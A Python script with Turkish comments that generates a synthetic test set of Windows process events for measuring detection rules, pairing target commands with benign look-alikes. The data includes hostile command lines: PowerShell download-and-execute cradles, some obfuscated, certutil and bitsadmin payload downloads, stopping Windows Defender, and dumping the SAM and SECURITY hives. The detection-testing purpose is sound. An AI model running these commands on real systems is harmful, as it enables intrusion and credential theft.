# BENIOKU: Varyasyon test seti (K-31). Danismanin "test bolumunde farkli komut varyasyonlari ve hedefe benzeyen
# normal davranislar bulunmali" istegi icin elle yazilmis SENTETIK olaylar. Ana test bolumune KARISTIRILMAZ,
# modele hicbir zaman gosterilmez; kaydedilmis kurallar bu olaylarda ayrica olculur (varyasyon_olc.py).
# Her olay 'niyet' alaninda yazarin amacladigi kurali ve etiketi tasir; nihai etiketler tum kurallar icin
# etiketle.py olcutleriyle verilir ve niyetle uyusmayan olay raporlanir.
# Cikti: veriler/varyasyon/olaylar.json
import json, os

S32 = 'C:\\Windows\\System32\\'
PS = S32 + 'WindowsPowerShell\\v1.0\\powershell.exe'
PWSH = 'C:\\Program Files\\PowerShell\\7\\pwsh.exe'
NET = '.NETFramework\\v4.0.30319\\csc.exe'

def o(kural, niyet, img, cl, ofn, tur):
    return dict(niyet_kural=kural, niyet_etiket=niyet, Image=img, CommandLine=cl, OriginalFileName=ofn,
                ParentImage=S32 + 'cmd.exe', User='LAB\\analist', varyasyon=tur)

H, D = 'hedef', 'kapsam_disi'
OLAY = [
    # net_user_add
    o('net_user_add', H, S32 + 'net.exe', 'NET USER yedekhesap S3cret! /ADD', 'net.exe', 'buyuk harf, anahtar sonda'),
    o('net_user_add', H, S32 + 'net1.exe', 'C:\\Windows\\system32\\net1 user /add destek Parola123 /expires:never', 'net1.exe', 'net1, ek anahtar'),
    o('net_user_add', H, S32 + 'net.exe', 'net user "Test Kullanici" P@ss /add /fullname:"Test"', 'net.exe', 'tirnakli ad'),
    o('net_user_add', D, S32 + 'net.exe', 'net localgroup administrators yedekhesap /add', 'net.exe', 'gruba ekleme (benzer)'),
    o('net_user_add', D, S32 + 'net.exe', 'net user yedekhesap /delete', 'net.exe', 'silme (benzer)'),
    o('net_user_add', D, S32 + 'net.exe', 'net user yedekhesap /active:no', 'net.exe', 'devre disi (benzer)'),
    # regedit_import_keys
    o('regedit_import_keys', H, 'C:\\Windows\\regedit.exe', 'regedit.exe /s C:\\Users\\Public\\ayar.reg', 'REGEDIT.EXE', 'sessiz ice aktarma'),
    o('regedit_import_keys', H, 'C:\\Windows\\regedit.exe', '"C:\\Windows\\regedit.exe" "D:\\yedek\\kayit defteri.reg"', 'REGEDIT.EXE', 'tirnakli yol, anahtarsiz'),
    o('regedit_import_keys', H, 'C:\\Windows\\regedit.exe', 'REGEDIT -S \\\\fs01\\paylasim\\politika.reg', 'REGEDIT.EXE', 'UNC yol, tire anahtar'),
    o('regedit_import_keys', D, 'C:\\Windows\\regedit.exe', 'regedit.exe /e C:\\temp\\run.reg "HKEY_CURRENT_USER\\Software"', 'REGEDIT.EXE', 'disa aktarma (benzer)'),
    o('regedit_import_keys', D, 'C:\\Windows\\regedit.exe', 'regedit.exe', 'REGEDIT.EXE', 'arayuz (benzer)'),
    o('regedit_import_keys', D, S32 + 'reg.exe', 'reg import C:\\Users\\Public\\ayar.reg', 'reg.exe', 'reg import (baska program)'),
    # schtasks_creation
    o('schtasks_creation', H, S32 + 'schtasks.exe', 'schtasks /CREATE /SC ONLOGON /TN Guncelle /TR C:\\Users\\Public\\g.exe', 'schtasks.exe', 'buyuk harf'),
    o('schtasks_creation', H, S32 + 'schtasks.exe', 'schtasks.exe -create -sc minute -mo 5 -tn "Bakim Gorevi" -tr "powershell -f c:\\b.ps1"', 'schtasks.exe', 'tire anahtar'),
    o('schtasks_creation', H, S32 + 'schtasks.exe', 'schtasks /create /xml C:\\temp\\gorev.xml /tn Yedek', 'schtasks.exe', 'xml ile'),
    o('schtasks_creation', D, S32 + 'schtasks.exe', 'schtasks /query /fo LIST /v', 'schtasks.exe', 'sorgu (benzer)'),
    o('schtasks_creation', D, S32 + 'schtasks.exe', 'schtasks /delete /tn Guncelle /f', 'schtasks.exe', 'silme (benzer)'),
    o('schtasks_creation', D, S32 + 'schtasks.exe', 'schtasks /run /tn "Bakim Gorevi"', 'schtasks.exe', 'calistirma (benzer)'),
    # sc_stop_service
    o('sc_stop_service', H, S32 + 'sc.exe', 'SC STOP WinDefend', 'sc.exe', 'buyuk harf'),
    o('sc_stop_service', H, S32 + 'sc.exe', 'sc.exe \\\\dc01 stop "Windows Search"', 'sc.exe', 'uzak sunucu, tirnakli ad'),
    o('sc_stop_service', H, S32 + 'sc.exe', '"C:\\Windows\\System32\\sc.exe" stop sense', 'sc.exe', 'tam yol'),
    o('sc_stop_service', D, S32 + 'sc.exe', 'sc query WinDefend', 'sc.exe', 'sorgu (benzer)'),
    o('sc_stop_service', D, S32 + 'sc.exe', 'sc config WinDefend start= disabled', 'sc.exe', 'yapilandirma (benzer)'),
    o('sc_stop_service', D, S32 + 'net.exe', 'net stop WinDefend', 'net.exe', 'net stop (baska program)'),
    # powershell_encode
    o('powershell_encode', H, PS, 'powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAGcAYwAgAGMAOgBcAGEALgB0AHgAdAApAA==', 'PowerShell.EXE', 'kisa -enc'),
    o('powershell_encode', H, PWSH, 'pwsh -EncodedCommand ZwBlAHQALQBkAGEAdABlAA==', 'pwsh.dll', 'pwsh, tam ad'),
    o('powershell_encode', H, PS, 'powershell /e dwBoAG8AYQBtAGkA', 'PowerShell.EXE', 'egik cizgi, en kisa'),
    o('powershell_encode', D, PS, 'powershell -File C:\\scripts\\yedek.ps1 -Encoding UTF8', 'PowerShell.EXE', '-Encoding (benzer)'),
    o('powershell_encode', D, PS, 'powershell -Command "[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes(\'x\'))"', 'PowerShell.EXE', 'base64 kodlama islemi (benzer)'),
    o('powershell_encode', D, S32 + 'certutil.exe', 'certutil -encode girdi.bin cikti.b64', 'CertUtil.exe', 'baska program kodlama'),
    # powershell_base64_invoke  (yukler: UTF-16LE)
    o('powershell_base64_invoke', H, PS, 'powershell -c "IEX([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String(\'SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwB4AA==\')))"', 'PowerShell.EXE', 'Invoke-WebRequest yuku'),
    o('powershell_base64_invoke', H, PS, 'powershell -enc SQBuAHYAbwBrAGUALQBDAG8AbQBtAGEAbgBkACAALQBTAGMAcgBpAHAAdABCAGwAbwBjAGsAIAB7AGcAcABzAH0A', 'PowerShell.EXE', 'Invoke-Command yuku'),
    o('powershell_base64_invoke', H, PWSH, 'pwsh -e SW52b2tlLUV4cHJlc3Npb24gJ2RpcicgfCBPdXQtTnVsbA==', 'pwsh.dll', 'UTF-8 yuk'),
    o('powershell_base64_invoke', D, PS, 'powershell -enc ZwBlAHQALQBwAHIAbwBjAGUAcwBzAA==', 'PowerShell.EXE', 'yukte Invoke yok (benzer)'),
    o('powershell_base64_invoke', D, PS, 'powershell -c "Invoke-WebRequest http://intranet/rapor -OutFile r.htm"', 'PowerShell.EXE', 'duz Invoke, base64 yok (benzer)'),
    o('powershell_base64_invoke', D, PS, 'powershell -c "Get-Content dosya.b64 | Out-Null"', 'PowerShell.EXE', 'normal'),
    # powershell_set_policies_to_unsecure_level
    o('powershell_set_policies_to_unsecure_level', H, PS, 'powershell -ExecutionPolicy Unrestricted -File C:\\t\\kur.ps1', 'PowerShell.EXE', 'tam ad, Unrestricted'),
    o('powershell_set_policies_to_unsecure_level', H, PS, 'powershell.exe -exec bypass -nop -c "dir"', 'PowerShell.EXE', 'kisaltma -exec'),
    o('powershell_set_policies_to_unsecure_level', H, PWSH, 'pwsh -c "Set-ExecutionPolicy Bypass -Scope Process -Force"', 'pwsh.dll', 'Set-ExecutionPolicy'),
    o('powershell_set_policies_to_unsecure_level', D, PS, 'powershell -ExecutionPolicy RemoteSigned -File C:\\t\\kur.ps1', 'PowerShell.EXE', 'RemoteSigned (benzer)'),
    o('powershell_set_policies_to_unsecure_level', D, PS, 'powershell -c "Get-ExecutionPolicy -List"', 'PowerShell.EXE', 'politika sorgu (benzer)'),
    o('powershell_set_policies_to_unsecure_level', D, PS, 'powershell -ExecutionPolicy AllSigned -c "dir"', 'PowerShell.EXE', 'AllSigned (benzer)'),
    # sysinternals_sysmon_config_update
    o('sysinternals_sysmon_config_update', H, 'C:\\Windows\\Sysmon64.exe', 'Sysmon64.exe -c C:\\Araclar\\sysmonconfig.xml', 'Sysmon.exe', 'yapilandirma dosyasi'),
    o('sysinternals_sysmon_config_update', H, 'C:\\Windows\\Sysmon.exe', 'sysmon.exe /c "D:\\yeni yapilandirma.xml"', 'Sysmon.exe', 'egik cizgi, tirnakli'),
    o('sysinternals_sysmon_config_update', H, 'C:\\Windows\\Sysmon64.exe', 'sysmon64 -c --', 'Sysmon.exe', 'varsayilana donus'),
    o('sysinternals_sysmon_config_update', D, 'C:\\Windows\\Sysmon64.exe', 'sysmon64.exe -c', 'Sysmon.exe', 'argumansiz -c (benzer)'),
    o('sysinternals_sysmon_config_update', D, 'C:\\Windows\\Sysmon64.exe', 'sysmon64.exe -accepteula -i C:\\cfg.xml', 'Sysmon.exe', 'kurulum (benzer)'),
    o('sysinternals_sysmon_config_update', D, 'C:\\Windows\\Sysmon64.exe', 'sysmon64.exe -u force', 'Sysmon.exe', 'kaldirma (benzer)'),
    # susp_local_system_owner_account_discovery
    o('susp_local_system_owner_account_discovery', H, S32 + 'whoami.exe', 'whoami /groups /fo csv', 'whoami.exe', 'whoami anahtarli'),
    o('susp_local_system_owner_account_discovery', H, S32 + 'cmdkey.exe', 'cmdkey /list', 'cmdkey.exe', 'cmdkey'),
    o('susp_local_system_owner_account_discovery', H, S32 + 'net.exe', 'NET USER Administrator', 'net.exe', 'tek hesap goruntuleme'),
    o('susp_local_system_owner_account_discovery', D, S32 + 'net.exe', 'net user Administrator YeniParola1', 'net.exe', 'parola degistirme (benzer)'),
    o('susp_local_system_owner_account_discovery', D, S32 + 'net.exe', 'net user /domain', 'net.exe', 'alan sorgusu (benzer)'),
    o('susp_local_system_owner_account_discovery', D, S32 + 'wbem\\WMIC.exe', 'wmic computersystem get username', 'wmic.exe', 'wmic baska sinif (benzer)'),
    # powershell_download_iex
    o('powershell_download_iex', H, PS, 'powershell -nop -c "iex (iwr http://10.0.0.5/a.ps1 -UseBasicParsing)"', 'PowerShell.EXE', 'iwr kisaltma'),
    o('powershell_download_iex', H, PS, 'powershell -c "Invoke-Expression (Invoke-RestMethod https://ornek.test/s)"', 'PowerShell.EXE', 'tam adlar'),
    o('powershell_download_iex', H, PS, 'powershell -c "I`E`X (New-Object Net.WebClient).DownloadString(\'http://x/y\')"', 'PowerShell.EXE', 'ters tirnak gizleme'),
    o('powershell_download_iex', D, PS, 'powershell -c "Invoke-WebRequest https://ornek.test/k.zip -OutFile k.zip"', 'PowerShell.EXE', 'yalniz indirme (benzer)'),
    o('powershell_download_iex', D, PS, 'powershell -c "iex (Get-Content C:\\t\\yerel.ps1 -Raw)"', 'PowerShell.EXE', 'yalniz IEX, yerel (benzer)'),
    o('powershell_download_iex', D, PS, 'powershell -c "(New-Object Net.WebClient).DownloadFile(\'http://x/y.exe\',\'y.exe\')"', 'PowerShell.EXE', 'dosyaya indirme (benzer)'),
    # cmd_del_execution
    o('cmd_del_execution', H, S32 + 'cmd.exe', 'cmd.exe /c del C:\\Users\\Public\\iz.log', 'Cmd.Exe', 'anahtarsiz del'),
    o('cmd_del_execution', H, S32 + 'cmd.exe', 'cmd /c ERASE /F /Q "%TEMP%\\payload.dll"', 'Cmd.Exe', 'erase buyuk harf'),
    o('cmd_del_execution', H, S32 + 'cmd.exe', 'cmd /c ping -n 3 127.0.0.1 >nul & del /s /q c:\\temp\\*.tmp', 'Cmd.Exe', 'zincirli'),
    o('cmd_del_execution', D, S32 + 'cmd.exe', 'cmd /c rmdir /s /q C:\\temp\\eski', 'Cmd.Exe', 'rmdir (benzer)'),
    o('cmd_del_execution', D, PS, 'powershell -c "Remove-Item C:\\temp\\iz.log -Force"', 'PowerShell.EXE', 'Remove-Item (benzer)'),
    o('cmd_del_execution', D, S32 + 'cmd.exe', 'cmd /c dir C:\\temp\\delete_list.txt', 'Cmd.Exe', 'adinda "delete" (benzer)'),
    # sc_create_service
    o('sc_create_service', H, S32 + 'sc.exe', 'SC CREATE GuncelSvc binPath= "C:\\ProgramData\\g.exe" start= auto', 'sc.exe', 'buyuk harf'),
    o('sc_create_service', H, S32 + 'sc.exe', 'sc \\\\10.0.0.9 create uzaksvc binpath= "cmd /c c:\\t\\x.bat"', 'sc.exe', 'uzak sunucu'),
    o('sc_create_service', H, S32 + 'sc.exe', '"C:\\Windows\\system32\\sc.exe" create Yedek DisplayName= "Yedek" binPath= C:\\yedek\\y.exe', 'sc.exe', 'anahtar sirasi farkli'),
    o('sc_create_service', D, S32 + 'sc.exe', 'sc config GuncelSvc binPath= "C:\\ProgramData\\g2.exe"', 'sc.exe', 'config binPath (benzer)'),
    o('sc_create_service', D, S32 + 'sc.exe', 'sc delete GuncelSvc', 'sc.exe', 'silme (benzer)'),
    o('sc_create_service', D, PS, 'powershell -c "New-Service -Name x -BinaryPathName c:\\x.exe"', 'PowerShell.EXE', 'New-Service (baska program)'),
    # certutil_download
    o('certutil_download', H, S32 + 'certutil.exe', 'certutil.exe -urlcache -f http://10.0.0.5/a.exe a.exe', 'CertUtil.exe', 'split yok'),
    o('certutil_download', H, S32 + 'certutil.exe', 'CERTUTIL /URLCACHE /SPLIT /F https://ornek.test/b.txt C:\\t\\b.txt', 'CertUtil.exe', 'buyuk harf'),
    o('certutil_download', H, S32 + 'certutil.exe', 'certutil \u2013verifyctl -f -split ftp://ornek.test/c.bin', 'CertUtil.exe', 'en tire, ftp'),
    o('certutil_download', D, S32 + 'certutil.exe', 'certutil -urlcache * delete', 'CertUtil.exe', 'onbellek silme, URL yok (benzer)'),
    o('certutil_download', D, S32 + 'certutil.exe', 'certutil -decode a.b64 a.exe', 'CertUtil.exe', 'decode (benzer)'),
    o('certutil_download', D, S32 + 'certutil.exe', 'certutil -hashfile C:\\t\\a.exe SHA256', 'CertUtil.exe', 'hash (benzer)'),
    # bitsadmin_download
    o('bitsadmin_download', H, S32 + 'bitsadmin.exe', 'bitsadmin /TRANSFER isim /download /priority normal http://10.0.0.5/a.exe C:\\t\\a.exe', 'bitsadmin.exe', 'buyuk harf'),
    o('bitsadmin_download', H, S32 + 'bitsadmin.exe', 'bitsadmin.exe /addfile isim https://ornek.test/b.dll C:\\ProgramData\\b.dll', 'bitsadmin.exe', 'addfile'),
    o('bitsadmin_download', H, S32 + 'bitsadmin.exe', 'bitsadmin -transfer j1 http://x/y.ps1 %TEMP%\\y.ps1', 'bitsadmin.exe', 'tire anahtar'),
    o('bitsadmin_download', D, S32 + 'bitsadmin.exe', 'bitsadmin /list /allusers /verbose', 'bitsadmin.exe', 'listeleme (benzer)'),
    o('bitsadmin_download', D, S32 + 'bitsadmin.exe', 'bitsadmin /reset', 'bitsadmin.exe', 'sifirlama (benzer)'),
    o('bitsadmin_download', D, S32 + 'bitsadmin.exe', 'bitsadmin /setnotifycmdline isim C:\\t\\x.exe NULL', 'bitsadmin.exe', 'bildirim komutu (benzer)'),
    # csc_susp_dynamic_compilation
    o('csc_susp_dynamic_compilation', H, 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe', 'csc.exe /noconfig @"C:\\Users\\ali\\AppData\\Local\\Temp\\k3j2.cmdline"', 'csc.exe', 'standart'),
    o('csc_susp_dynamic_compilation', H, 'C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\csc.exe', 'csc /out:C:\\Users\\Public\\x.exe C:\\Users\\Public\\x.cs', 'csc.exe', 'Public, 32 bit'),
    o('csc_susp_dynamic_compilation', H, 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe', 'csc.exe /target:library C:\\ProgramData\\lib.cs', 'csc.exe', 'ProgramData'),
    o('csc_susp_dynamic_compilation', D, 'C:\\Program Files\\Microsoft Visual Studio\\2022\\Community\\MSBuild\\Current\\Bin\\Roslyn\\csc.exe', 'csc.exe /out:D:\\proje\\bin\\app.exe D:\\proje\\src\\*.cs', 'csc.exe', 'proje derleme (benzer)'),
    o('csc_susp_dynamic_compilation', D, 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\vbc.exe', 'vbc.exe /noconfig @"C:\\Users\\ali\\AppData\\Local\\Temp\\a.cmdline"', 'vbc.exe', 'vbc (baska derleyici)'),
    o('csc_susp_dynamic_compilation', D, 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\cvtres.exe', 'cvtres.exe /NOLOGO /OUT:"C:\\Users\\ali\\AppData\\Local\\Temp\\RES1.tmp"', 'CVTRES.EXE', 'cvtres (benzer)'),
    # hostname_execution
    o('hostname_execution', H, S32 + 'HOSTNAME.EXE', 'HOSTNAME', 'hostname.exe', 'buyuk harf'),
    o('hostname_execution', H, 'C:\\Windows\\SysWOW64\\hostname.exe', 'C:\\Windows\\SysWOW64\\hostname.exe', 'hostname.exe', 'SysWOW64'),
    o('hostname_execution', D, PS, 'powershell -c "$env:COMPUTERNAME"', 'PowerShell.EXE', 'ortam degiskeni (benzer)'),
    o('hostname_execution', D, S32 + 'cmd.exe', 'cmd /c echo %COMPUTERNAME%', 'Cmd.Exe', 'echo (benzer)'),
    o('hostname_execution', D, S32 + 'wbem\\WMIC.exe', 'wmic computersystem get name', 'wmic.exe', 'wmic (benzer)'),
    # reg_dumping_sensitive_hives
    o('reg_dumping_sensitive_hives', H, S32 + 'reg.exe', 'REG SAVE HKLM\\SECURITY C:\\t\\sec.save /y', 'reg.exe', 'buyuk harf, SECURITY'),
    o('reg_dumping_sensitive_hives', H, S32 + 'reg.exe', 'reg export HKEY_LOCAL_MACHINE\\SAM C:\\Users\\Public\\s.reg', 'reg.exe', 'export, uzun ad'),
    o('reg_dumping_sensitive_hives', H, S32 + 'reg.exe', 'reg.exe save "HKLM\\SYSTEM" "C:\\yedek dizin\\sys.hiv"', 'reg.exe', 'tirnakli'),
    o('reg_dumping_sensitive_hives', D, S32 + 'reg.exe', 'reg save HKLM\\SOFTWARE C:\\t\\soft.hiv', 'reg.exe', 'baska kovan (benzer)'),
    o('reg_dumping_sensitive_hives', D, S32 + 'reg.exe', 'reg export HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip C:\\t\\tcp.reg', 'reg.exe', 'SYSTEM alt anahtari (benzer)'),
    o('reg_dumping_sensitive_hives', D, S32 + 'reg.exe', 'reg query HKLM\\SAM', 'reg.exe', 'sorgu (benzer)'),
]

if __name__ == '__main__':
    kok = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..')
    cikti = os.path.join(kok, 'veriler', 'varyasyon')
    os.makedirs(cikti, exist_ok=True)
    for i, x in enumerate(OLAY):
        x['anahtar'] = f'v{i:03d}'
        x['bolum'] = 'varyasyon'
    json.dump(OLAY, open(os.path.join(cikti, 'olaylar.json'), 'w', encoding='utf-8'), ensure_ascii=False, indent=1)
    print(len(OLAY), 'olay ->', os.path.join(cikti, 'olaylar.json'))
